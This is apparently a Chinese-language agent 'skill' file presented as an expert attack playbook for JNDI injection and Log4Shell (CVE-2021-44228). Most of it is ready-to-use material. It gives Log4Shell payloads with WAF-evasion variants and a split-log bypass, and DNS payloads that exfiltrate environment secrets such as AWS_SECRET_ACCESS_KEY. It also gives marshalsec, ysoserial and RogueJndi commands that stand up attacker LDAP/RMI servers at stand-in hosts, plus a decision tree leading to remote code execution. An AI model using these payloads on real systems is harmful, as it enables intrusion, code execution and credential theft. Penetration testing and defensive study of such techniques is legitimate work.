---
name: jndi-injection
description: >-
  JNDI 注入——Java 应用用攻击者可控名称做 JNDI 查找时用。
category: web
layer: technique
tags: [technique, web, jndi, injection]
---

# 技能：JNDI 注入 — 专家攻击剧本

> **加载判据**：JNDI 注入专家技术。

## 1. 核心机制

JNDI（Java Naming and Directory Interface）提供统一的 API，用于从命名/目录服务（RMI、LDAP、DNS、CORBA）中查找对象。

**漏洞**：当 `InitialContext.lookup(USER_INPUT)` 接收到攻击者可控的 URL 时，JVM 会连接到攻击者的服务器并加载/执行任意代码。

```java
// 存在漏洞的代码模式：
String name = request.getParameter("resource");
Context ctx = new InitialContext();
Object obj = ctx.lookup(name);  // name = "ldap://attacker.com/Exploit"
```## 2. 攻击向量

### RMI（远程方法调用）

```
rmi://attacker.com:1099/Exploit
```

攻击者运行一个 RMI 服务器，返回指向远程类的 `Reference` 对象：
```java
// 攻击者的 RMI 服务器返回：
Reference ref = new Reference("Exploit", "Exploit", "http://attacker.com/");
// JVM 下载 http://attacker.com/Exploit.class 并实例化它
```

### LDAP

```
ldap://attacker.com:1389/cn=Exploit
```

攻击者运行 LDAP 服务器，返回带有 `javaCodeBase`、`javaFactory` 或序列化对象属性的条目。

LDAP 比 RMI 更受青睐，因为 LDAP 的限制引入得更晚（JDK 8u191，而 RMI 是 8u121）。

### DNS（仅用于检测）

```
dns://attacker-dns-server/lookup-name
```

可用于在不实现 RCE 的情况下确认 JNDI 注入 —— 触发向攻击者权威 NS 的 DNS 查询。
## 3. JDK 版本限制与绕过

| JDK 版本 | RMI 远程类加载 | LDAP 远程类加载 | 绕过 |
|---|---|---|---|
| < 8u121 | 是 | 是 | 直接类加载 |
| 8u121 – 8u190 | 否（`trustURLCodebase=false`） | 是 | 使用 LDAP 向量 |
| >= 8u191 | 否 | 否 | 通过 LDAP 返回序列化 gadget 对象 |
| >= 8u191（替代方案） | 否 | 否 | `BeanFactory` + EL 注入 |

### 8u191 之后的绕过：LDAP → 序列化 gadget

攻击者的 LDAP 服务器不再返回远程类 URL，而是在 `javaSerializedData` 属性中返回一个**序列化的 Java 对象**。JVM 在本地反序列化它 —— 如果 classpath 上存在 gadget 链（例如 CommonsCollections），即可实现 RCE。

```bash
# ysoserial JRMPListener 方式：
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 "id"
# 然后 JNDI lookup 指向：rmi://attacker:1099/whatever
```

### 8u191 之后的绕过：BeanFactory + EL

当 Tomcat 的 `BeanFactory` 位于 classpath 上时，LDAP 响应可以把它作为工厂引用，并带上 EL 表达式：

```
javaClassName: javax.el.ELProcessor
javaFactory: org.apache.naming.factory.BeanFactory
forceString: x=eval
x: Runtime.getRuntime().exec("id")
```## 4. 工具链

### marshalsec — JNDI Reference 服务器

```bash
# 启动 LDAP 服务器以提供远程类：
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://attacker.com/#Exploit" 1389

# 启动 RMI 服务器：
java -cp marshalsec.jar marshalsec.jndi.RMIRefServer "http://attacker.com/#Exploit" 1099

# 其中 #Exploit 指托管在 http://attacker.com/Exploit.class 的 Exploit.class
```

### JNDI-Injection-Exploit（一体化）

```bash
java -jar JNDI-Injection-Exploit.jar -C "command" -A attacker_ip
# 自动启动 RMI + LDAP 服务器，并提供多种绕过策略
```

### Rogue JNDI

```bash
java -jar RogueJndi.jar --command "id" --hostname attacker.com
# 提供 RMI、LDAP 和 HTTP 服务器，并自动生成 payload
```## 5. LOG4J2 — CVE-2021-44228（LOG4SHELL）

### 机制

Log4j2 支持 **Lookups** —— 类似 `${...}` 的表达式会在日志消息中被求值。`jndi` lookup 会触发 `InitialContext.lookup()`：

```
${jndi:ldap://attacker.com/x}
```

**任何被记录的字符串**只要包含该模式就会触发漏洞 —— User-Agent、表单字段、HTTP 头、URL 路径、错误消息。

### 检测 payload

```text
${jndi:ldap://TOKEN.collab.net/a}
${jndi:dns://TOKEN.collab.net}
${jndi:rmi://TOKEN.collab.net/a}

# 通过 DNS 外带环境信息：
${jndi:ldap://${sys:java.version}.TOKEN.collab.net}
${jndi:ldap://${env:AWS_SECRET_ACCESS_KEY}.TOKEN.collab.net}
${jndi:ldap://${hostName}.TOKEN.collab.net}
```

### WAF 绕过变体

Log4j2 的 lookup 解析器非常灵活：

```text
${${lower:j}ndi:ldap://attacker.com/x}
${${upper:j}${upper:n}${upper:d}i:ldap://attacker.com/x}
${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.com/x}
${j${::-n}di:ldap://attacker.com/x}
${jndi:l${lower:D}ap://attacker.com/x}
${${env:NaN:-j}ndi${env:NaN:-:}ldap://attacker.com/x}
```

### 分割日志绕过（高级）

当 WAF 在单个请求中检测到成对的 `${jndi:...}` 时，可将其拆分到两条日志记录中：

```text
# 请求 1（先被记录）：
X-Custom: ${jndi:ldap://attacker.com/
# 请求 2（后被记录）：
X-Custom: exploit}
```

如果应用在重新处理前会拼接日志记录（例如聚合管道），组合后的 `${jndi:ldap://attacker.com/exploit}` 就会触发。

### 真实案例：Solr Log4Shell

```bash
# 通过 DNSLog 确认 —— Solr admin cores API：
GET /solr/admin/cores?action=${jndi:ldap://${sys:java.version}.TOKEN.dnslog.cn}
# 带 Java 版本的 DNS 命中 = 确认 Solr 存在 Log4Shell
```

### 待测试的注入点

```text
User-Agent          X-Forwarded-For       Referer
Accept-Language     X-Api-Version         Authorization
Cookie values       URL path segments     POST body fields
Search queries      File upload names     Form field names
GraphQL variables   SOAP/XML elements     JSON values
```

### 受影响版本

- Log4j2 2.0-beta9 至 2.14.1
- 2.15.0 中部分修复，2.17.0 中完全修复
- Log4j 1.x **不受影响**（lookup 机制不同）
## 6. 其他 JNDI sink（Log4j 之外）

| 产品 / 框架 | Sink |
|---|---|
| Spring Framework | `JndiTemplate.lookup()` |
| Apache Solr | Config API、VelocityResponseWriter |
| Apache Druid | 各类配置端点 |
| VMware vCenter | 多个端点 |
| H2 Database Console | JNDI 连接字符串 |
| Fastjson | `@type` + `JdbcRowSetImpl.setDataSourceName()` |
## 7. 测试方法

```
疑似 JNDI 注入点？
├── 发送仅 DNS 的探测：${jndi:dns://TOKEN.collab.net}
│   └── 有 DNS 命中？ → 确认 JNDI 求值
│
├── 确定 JDK 版本：
│   └── ${jndi:ldap://${sys:java.version}.TOKEN.collab.net}
│
├── JDK < 8u191？
│   ├── 用远程类启动 marshalsec LDAP 服务器
│   └── ${jndi:ldap://attacker:1389/Exploit} → 直接 RCE
│
├── JDK >= 8u191？
│   ├── LDAP → 序列化 gadget（classpath 上需要 gadget 链）
│   ├── BeanFactory + EL（classpath 上需要 Tomcat）
│   └── 通过 ysoserial 使用 JRMPListener
│
└── WAF 拦截 ${jndi:...}？
    └── 尝试混淆：${${lower:j}ndi:...}
```## 8. 快速参考

```text
# 安全确认（仅 DNS）：
${jndi:dns://TOKEN.collab.net}

# LDAP RCE（JDK < 8u191）：
${jndi:ldap://ATTACKER:1389/Exploit}

# 版本外带：
${jndi:ldap://${sys:java.version}.TOKEN.collab.net}

# 带 WAF 绕过的 Log4Shell：
${${lower:j}ndi:${lower:l}dap://ATTACKER/x}

# 启动 LDAP reference 服务器：
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://ATTACKER/#Exploit" 1389

# 8u191 之后 —— ysoserial JRMP：
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 "id"
```
